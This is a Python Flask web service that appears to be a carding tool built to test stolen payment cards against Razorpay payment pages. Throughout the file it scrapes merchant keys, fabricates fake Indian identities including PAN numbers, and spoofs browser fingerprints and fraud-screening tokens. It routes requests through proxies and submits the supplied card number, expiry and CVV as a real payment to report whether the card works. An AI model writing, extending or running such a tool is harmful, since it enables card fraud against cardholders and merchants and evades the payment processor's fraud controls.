from flask import Flask, request, jsonify
import requests, random, string, hashlib, secrets, base64, json, re, time, os
from urllib.parse import urlparse, quote
requests.packages.urllib3.disable_warnings()

app = Flask(__name__)
app.json.sort_keys = False

base = "QFJlZGFjdHh4"

def show_base(dev):
    try:
        return base64.b64decode(dev).decode()
    except Exception:
        return dev

BASE62 = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
first_names = ["Aarav","Vivaan","Aditya","Vihaan","Arjun","Sai","Ishaan","Rohan","Karan","Rahul","Ravi","Amit","Vikram","Anil","Sunil","Rajesh","Sanjay","Deepak","Manoj","Suresh"]
last_names = ["Sharma","Patel","Singh","Verma","Gupta","Reddy","Kumar","Joshi","Mehta","Nair","Shah","Das","Bose","Chopra","Malhotra","Saxena","Rao","Desai","Pillai","Menon"]
streets = ["MG Road","Park Street","Church Street","Linking Road","Banjara Hills","Civil Lines","Marine Drive","Connaught Place","Sector 62","Bannerghatta Road","Lavelle Road","Sadar Bazaar"]
cities = ["Mumbai","Delhi","Bangalore","Hyderabad","Chennai","Kolkata","Pune","Ahmedabad","Jaipur","Lucknow","Surat","Indore"]
pincodes = ["400001","110001","560001","500001","600001","700001","380001","302001","226001","452001","160001","800001"]

def rand_phone():
    return "+91" + str(random.choice([6,7,8,9])) + ''.join(str(random.randint(0,9)) for _ in range(9))
def rand_name():
    return random.choice(first_names) + " " + random.choice(last_names)
def rand_email(n):
    return n.lower().replace(" ",".") + str(random.randint(1,99)) + "@gmail.com"
def rand_address():
    i = random.randint(0, len(cities)-1)
    return f"{random.randint(1,999)} {random.choice(streets)}, {cities[i]}- {pincodes[i]}"
def rand_pan():
    return ''.join(random.choices(string.ascii_uppercase,k=5)) + ''.join(random.choices(string.digits,k=4)) + random.choice(string.ascii_uppercase)

def parse_proxy(p):
    if not p: return None
    p = p.strip()
    scheme = "http"
    if '://' in p:
        s = p.split('://')
        if s[0].lower() in ("http","https","socks4","socks5"):
            scheme = s[0].lower()
            p = s[1]
    body = p
    if '@' in body:
        auth, host = body.rsplit('@', 1)
        user, _, pwd = auth.partition(':')
        body = f"{user}:{pwd}@{host}"
    elif body.count(':') == 3:
        ip, port, user, pwd = body.split(':')
        body = f"{user}:{pwd}@{ip}:{port}"
    url = f"{scheme}://{body}"
    return {"http": url, "https": url}

def clean_site_url(site_url):
    site_url = site_url.rstrip()
    while site_url.endswith('?') or site_url.endswith('&'):
        site_url = site_url[:-1]
    return site_url

def balance_json(html, start):
    depth = 0
    in_str = False
    escape = False
    for i in range(start, len(html)):
        c = html[i]
        if escape:
            escape = False
            continue
        if c == '\\' and in_str:
            escape = True
            continue
        if c == '"':
            in_str = not in_str
            continue
        if in_str:
            continue
        if c == '{':
            depth += 1
        elif c == '}':
            depth -= 1
            if depth == 0:
                return html[start:i+1]
    return None

def extract_page_data(html):
    # all known razorpay page data injection patterns
    patterns = [
        r'var\s+data\s*=\s*(\{)',
        r'window\.__init_data__\s*=\s*(\{)',
        r'window\.initialData\s*=\s*(\{)',
        r'__razorpay_data__\s*=\s*(\{)',
        r'window\.__data__\s*=\s*(\{)',
        r'window\.rzpData\s*=\s*(\{)',
        r'window\[[\'""]rzp_data[\'""]]\s*=\s*(\{)',
        r'"key_id"\s*:\s*"rzp_[^"]+"\s*,',  # direct key_id anchor
    ]

    # try pattern-anchored extraction
    for pat in patterns[:-1]:
        m = re.search(pat, html, re.DOTALL)
        if m:
            start = m.start(1)
            raw = balance_json(html, start)
            if raw:
                try:
                    d = json.loads(raw)
                    if ("key_id" in d or "payment_link" in d
                            or ("merchant" in d and "key_id" in (d.get("merchant") or {}))
                            or "keyless_header" in d):
                        return d
                except Exception:
                    pass

    # scan every { in page, try to parse, keep first with key_id + payment_link
    for m in re.finditer(r'\{', html):
        start = m.start()
        raw = balance_json(html, start)
        if not raw or len(raw) < 100:
            continue
        try:
            d = json.loads(raw)
            if isinstance(d, dict) and "payment_link" in d and (
                "key_id" in d
                or "keyless_header" in d
                or "key_id" in (d.get("merchant") or {})
            ):
                return d
        except Exception:
            continue

    # last resort: find rzp_ key_id and walk back to opening brace
    for m in re.finditer(r'"key_id"\s*:\s*"(rzp_[^"]+)"', html):
        pos = m.start()
        # walk backwards to find the containing {
        depth = 0
        for i in range(pos, -1, -1):
            if html[i] == '}': depth += 1
            elif html[i] == '{':
                if depth == 0:
                    raw = balance_json(html, i)
                    if raw:
                        try:
                            d = json.loads(raw)
                            if "payment_link" in d:
                                return d
                        except Exception:
                            pass
                    break
                else:
                    depth -= 1

    return None

def fetch_site(site_url, session, ua):
    """Try multiple accept headers/approaches to get the page data."""
    headers_list = [
        {
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "User-Agent": ua,
            "Accept-Language": "en-IN,en;q=0.9",
            "Accept-Encoding": "gzip, deflate, br",
        },
        {
            "Accept": "text/html,*/*",
            "User-Agent": ua,
            "Accept-Language": "en-US,en;q=0.9",
        },
        {
            "Accept": "*/*",
            "User-Agent": "python-requests/2.31.0",
        },
    ]
    for hdrs in headers_list:
        try:
            r = session.get(site_url, verify=False, timeout=30, headers=hdrs, allow_redirects=True)
            if r.status_code < 400:
                data = extract_page_data(r.text)
                if data is not None:
                    return r, data
        except Exception:
            continue
    # return last response even if data not found
    try:
        r = session.get(site_url, verify=False, timeout=30, headers=headers_list[0], allow_redirects=True)
        return r, None
    except Exception as e:
        return None, None

def check_site(site_url, proxy=None, cc=None):
    parts = cc.split("|")
    cc_num = parts[0].strip()
    mm = parts[1].strip().zfill(2)
    yy = parts[2].strip()[-2:]
    cvv = parts[3].strip()

    site_url = clean_site_url(site_url)

    name = rand_name()
    phone = rand_phone()
    email = rand_email(name)
    address = rand_address()
    pan = rand_pan()
    h = hashlib.sha1(secrets.token_bytes(16)).hexdigest()
    ts = str(int(time.time() * 1000))
    rnd = str(random.randrange(10**8)).zfill(8)
    rzp_device_id = f"1.{h}.{ts}.{rnd}"
    rzp_unified_session_id = ''.join(secrets.choice(BASE62) for _ in range(14))

    parsed = urlparse(site_url)
    page_origin = parsed.scheme + "://" + (parsed.hostname or "pages.razorpay.com")

    session = requests.Session()
    if proxy:
        session.proxies.update(proxy)

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"

    try:
        js = session.get("https://checkout.razorpay.com/v1/checkout.js", verify=False, timeout=15).text
        m = re.search(r'g="([a-f0-9]{40})"', js)
        BUILD = m.group(1) if m else "afa3662e035e66c495f2ddc21c6f030530870f53"
        m = re.search(r'build_v1:"([a-f0-9]{40})"', js)
        BUILD_V1 = m.group(1) if m else "da4ee3f43a28ad81dba8ed06daf899a4520c691f"
    except Exception:
        BUILD = "afa3662e035e66c495f2ddc21c6f030530870f53"
        BUILD_V1 = "da4ee3f43a28ad81dba8ed06daf899a4520c691f"

    session.cookies.set("_rzp_unified_session_id", rzp_unified_session_id, domain=".razorpay.com")

    r, init_data = fetch_site(site_url, session, ua)

    if r is None:
        return "site fetch error: connection failed"
    if r.status_code >= 400:
        return f"site returned HTTP {r.status_code}"
    if init_data is None:
        snippet = r.text[:500].replace('\n', ' ')
        return f"page data not found | status={r.status_code} | url={r.url} | snippet={snippet}"

    if "error_code" in init_data:
        return str(init_data.get("message", "page error"))[:200]

    def _nonempty(v):
        return v if (v and str(v).strip()) else None

    # 1. root key_id (may be "" on keyless pages — treat as missing)
    kyid = _nonempty(init_data.get("key_id"))
    # 2. merchant.key_id
    if not kyid:
        kyid = _nonempty((init_data.get("merchant") or {}).get("key_id"))
    # 3. checkout.key_id
    if not kyid:
        kyid = _nonempty((init_data.get("checkout") or {}).get("key_id"))
    # 4. payment_link.merchant_id
    if not kyid:
        kyid = _nonempty((init_data.get("payment_link") or {}).get("merchant_id"))
    # 5. keyless_header — encoded as base64 JSON: {"key_id":"rzp_live_xxx",...}
    if not kyid:
        klh_raw = init_data.get("keyless_header", "")
        # try decode base64
        try:
            klh_dec = base64.b64decode(klh_raw + "==").decode("utf-8", errors="ignore")
            m_klh = re.search(r'"key_id"\s*:\s*"(rzp_(?:live|test)_[A-Za-z0-9]+)"', klh_dec)
            if m_klh:
                kyid = m_klh.group(1)
        except Exception:
            pass
    # 6. keyless_header raw string scan
    if not kyid:
        klh_raw = init_data.get("keyless_header", "")
        m_klh = re.search(r'(rzp_(?:live|test)_[A-Za-z0-9]+)', klh_raw)
        if m_klh:
            kyid = m_klh.group(1)
    # 7. scan full page HTML
    if not kyid:
        m_raw = re.search(r'"key(?:_id)?"\s*:\s*"(rzp_(?:live|test)_[A-Za-z0-9]{6,})"', r.text)
        if m_raw:
            kyid = m_raw.group(1)
    if not kyid:
        # dump first 200 chars of keyless_header to help debug
        klh_peek = str(init_data.get("keyless_header", ""))[:200]
        return f"key_id unresolvable | root_key_id={repr(init_data.get('key_id'))} | klh_peek={klh_peek}"

    pl = init_data.get("payment_link", {})
    plink = pl.get("id")
    if not plink:
        return "payment_link id not found"

    items = pl.get("payment_page_items", [])
    if not items:
        return "payment_page_items empty"
    ppid = items[0]["id"]

    klh = init_data.get("keyless_header", "")
    klh_url = quote(klh.encode('utf-8'), safe='')

    try:
        item_amt = items[0].get("item", {}).get("amount")
        amo = int(item_amt) if item_amt else int(pl.get("min_amount_value", 100))
    except Exception:
        amo = 100
    if amo < 1:
        amo = 100

    h_order = {
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "Origin": page_origin,
        "Referer": page_origin + "/",
        "User-Agent": ua,
        "Accept-Language": "en-US,en;q=0.9",
        "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
    }
    resp_o = session.post(
        f"https://api.razorpay.com/v1/payment_pages/{plink}/order",
        headers=h_order,
        json={"notes": {"comment": "", "name": name}, "line_items": [{"payment_page_item_id": ppid, "amount": amo}]},
        verify=False, timeout=30,
    )
    try:
        od = json.loads(resp_o.text)
        if "error" in od:
            return str(od["error"].get("description", "order failed"))[:200]
        order_id = od["order"]["id"]
        checkout_id = order_id.split("_")[1]
    except Exception:
        return f"order HTTP {resp_o.status_code}: {resp_o.text[:150]}"

    h_pub = {
        "Accept": "text/html,*/*",
        "Referer": page_origin + "/",
        "User-Agent": ua,
        "Accept-Language": "en-US,en;q=0.9",
        "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
    }
    params_pub = {
        "traffic_env": "canary", "build": BUILD, "build_v1": BUILD_V1,
        "checkout_v2": "1", "new_session": "1", "keyless_header": klh,
        "rzp_device_id": rzp_device_id, "unified_session_id": rzp_unified_session_id,
    }
    r_pub = session.get("https://api.razorpay.com/v1/checkout/public", params=params_pub, headers=h_pub, verify=False, timeout=30)

    sessid = ""
    for pat in [
        r'window\.session_token\s*=\s*"([^"]+)"',
        r'"session_token"\s*:\s*"([^"]+)"',
        r"session_token\s*[:=]\s*['\"]([A-Za-z0-9_\-]{20,})['\"]",
    ]:
        m = re.search(pat, r_pub.text)
        if m:
            sessid = m.group(1)
            break
    if not sessid:
        try:
            sessid = json.loads(r_pub.text).get("session_token", "")
        except Exception:
            pass
    if not sessid:
        return f"session_token not found | pub_status={r_pub.status_code}"

    referer_base = f"https://api.razorpay.com/v1/checkout/public?traffic_env=canary&build={BUILD}&build_v1={BUILD_V1}&checkout_v2=1&new_session=1&unified_session_id={rzp_unified_session_id}&session_token={sessid}"

    session.post(
        "https://api.razorpay.com/v2/standard_checkout/preferences",
        params={"x_entity_id": order_id, "session_token": sessid, "keyless_header": klh},
        headers={"Accept": "*/*", "Content-type": "application/json", "Origin": "https://api.razorpay.com",
                 "Referer": referer_base, "User-Agent": ua, "x-session-token": sessid},
        data=json.dumps({"identifiers": {}, "action": "get"}),
        verify=False, timeout=30,
    )

    r_co = session.post(
        "https://api.razorpay.com/v1/standard_checkout/checkout/order",
        params={"key_id": kyid, "session_token": sessid, "keyless_header": klh},
        headers={"Accept": "*/*", "Content-type": "application/x-www-form-urlencoded",
                 "Origin": "https://api.razorpay.com", "Referer": referer_base,
                 "User-Agent": ua, "x-session-token": sessid},
        data={
            "notes[email]": email, "notes[phone]": phone[3:], "payment_link_id": plink,
            "key_id": kyid, "contact": phone, "email": email, "currency": "INR",
            "_[integration]": "payment_pages", "_[device.id]": rzp_device_id,
            "_[library]": "checkoutjs", "_[library_src]": "no-src", "_[current_script_src]": "no-src",
            "_[platform]": "browser", "_[env]": "", "_[is_magic_script]": "false", "_[os]": "windows",
            "_[shield][fhash]": h, "_[shield][tz]": "330", "_[device_id]": rzp_device_id,
            "_[build]": BUILD, "_[shield][os]": "windows", "_[shield][platform]": "browser",
            "_[shield][browser]": "chrome", "_[request_index]": "0",
            "amount": amo, "order_id": order_id, "method": "card", "checkout_id": checkout_id,
        },
        verify=False, timeout=30,
    )
    try:
        coid_local = json.loads(r_co.text).get("checkout_id", checkout_id)
    except Exception:
        coid_local = checkout_id

    session.post(
        f"https://api.razorpay.com/payments_cross_border_live/v1/checkout/cb_flows?x_entity_id={order_id}&keyless_header={klh_url}",
        headers={"Accept": "*/*", "Content-type": "application/json", "User-Agent": ua,
                 "x-session-token": sessid, "Origin": "https://api.razorpay.com", "Referer": referer_base},
        json={
            "identifiers": {"merchant": {"country": "IN"}, "card": {"country": "US", "dcc_blacklist": False, "network": "visa"},
                            "method": "card", "payment_currency": "INR"},
            "forex_charges": {"amount": amo, "currency": "INR", "filters": {"method": "card"}},
        },
        verify=False, timeout=30,
    )

    token_create = base64.b64encode(json.dumps([
        {"name": "sardine", "metadata": {"session_id": coid_local}},
        {"name": "stripe_radar", "metadata": {"session_id": "rse_" + ''.join(secrets.choice(string.ascii_letters + string.digits) for _ in range(22))}},
    ], separators=(',', ':')).encode()).decode()

    r_final = session.post(
        "https://api.razorpay.com/v1/standard_checkout/payments/create/ajax",
        params={"x_entity_id": order_id, "session_token": sessid, "keyless_header": klh},
        headers={"Accept": "*/*", "Content-type": "application/x-www-form-urlencoded",
                 "Origin": "https://api.razorpay.com", "Referer": referer_base,
                 "User-Agent": ua, "x-session-token": sessid,
                 "Accept-Language": "en-US,en;q=0.9",
                 "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
                 "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"'},
        data={
            "user_risk_providers_token": token_create,
            "notes[comment]": "", "notes[email]": email, "notes[phone]": phone[3:],
            "notes[full_name_of_the_donor]": name, "notes[full_address_of_the_donor]": address,
            "notes[pan_number]": pan,
            "payment_link_id": plink, "key_id": kyid, "contact": phone, "email": email,
            "currency": "INR", "_[integration]": "payment_pages", "_[checkout_id]": coid_local,
            "_[device.id]": rzp_device_id, "_[library]": "checkoutjs",
            "_[library_src]": "no-src", "_[current_script_src]": "no-src",
            "_[platform]": "browser", "_[env]": "", "_[is_magic_script]": "false", "_[os]": "windows",
            "_[referer]": site_url, "_[shield][fhash]": h, "_[shield][tz]": "330",
            "_[device_id]": rzp_device_id, "_[build]": BUILD, "_[request_index]": "1",
            "amount": amo, "order_id": order_id, "method": "card",
            "card[number]": cc_num, "card[cvv]": cvv, "card[name]": name,
            "card[expiry_month]": mm, "card[expiry_year]": yy,
            "save": "0",
        },
        verify=False, timeout=30,
    )
    txt = r_final.text
    try:
        j = json.loads(txt)
        if isinstance(j, dict) and "error" in j:
            desc = str(j["error"].get("description", txt))[:200]
            return desc.split(".")[0] + "."
        if isinstance(j, dict) and "payment_id" in j:
            return f"payment_id: {j['payment_id']} | redirect: {str(j.get('redirect')).lower()}"
    except Exception:
        pass
    return txt[:200]

@app.route("/debug", methods=["GET"])
def debug():
    site = request.args.get("site", "").strip()
    if not site:
        return jsonify({"error": "site param required"}), 400
    site = clean_site_url(site)
    session = requests.Session()
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
    r, init_data = fetch_site(site, session, ua)
    if r is None:
        return jsonify({"error": "fetch failed"})
    if init_data is None:
        return jsonify({"status": r.status_code, "url": r.url, "html_snippet": r.text[:800]})
    # decode keyless_header if present
    klh = init_data.get("keyless_header", "")
    klh_decoded = None
    try:
        klh_decoded = base64.b64decode(klh + "==").decode("utf-8", errors="ignore")
    except Exception:
        klh_decoded = klh
    return jsonify({
        "keys": list(init_data.keys()),
        "key_id": init_data.get("key_id"),
        "merchant": init_data.get("merchant"),
        "keyless_header_raw": klh[:300],
        "keyless_header_decoded": klh_decoded[:300] if klh_decoded else None,
        "payment_link_id": (init_data.get("payment_link") or {}).get("id"),
        "payment_link_merchant_id": (init_data.get("payment_link") or {}).get("merchant_id"),
    })

@app.route("/", methods=["GET"])
def index():
    return jsonify({"status": "ok", "message": "Razorpay API running", "dev": show_base(base)})

@app.route("/razorpay", methods=["GET"])
def razorpay():
    site = request.args.get("site", "").strip()
    cc = request.args.get("cc", "").strip()
    proxy_str = request.args.get("proxy", "").strip()

    if not site:
        return jsonify({"CC": cc, "Response": "Site is required", "Site": site, "Time": "0s", "Dev": base}), 400
    if not cc:
        return jsonify({"CC": cc, "Response": "CC is required", "Site": site, "Time": "0s", "Dev": base}), 400

    proxy = parse_proxy(proxy_str) if proxy_str else None

    start = time.time()
    try:
        msg = check_site(site, proxy, cc)
    except Exception as e:
        msg = str(e)
    elapsed = f"{round(time.time() - start, 2)}s"

    return jsonify({
        "CC": cc,
        "Response": msg[:300],
        "Site": site,
        "Time": elapsed,
        "Dev": show_base(base),
    })

if __name__ == "__main__":
    import logging, sys
    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:
        pass
    logging.getLogger("werkzeug").setLevel(logging.ERROR)
    port = int(os.environ.get("PORT", 8080))
    print("API IS RUNNING...", flush=True)
    app.run(host="0.0.0.0", port=port, threaded=True)
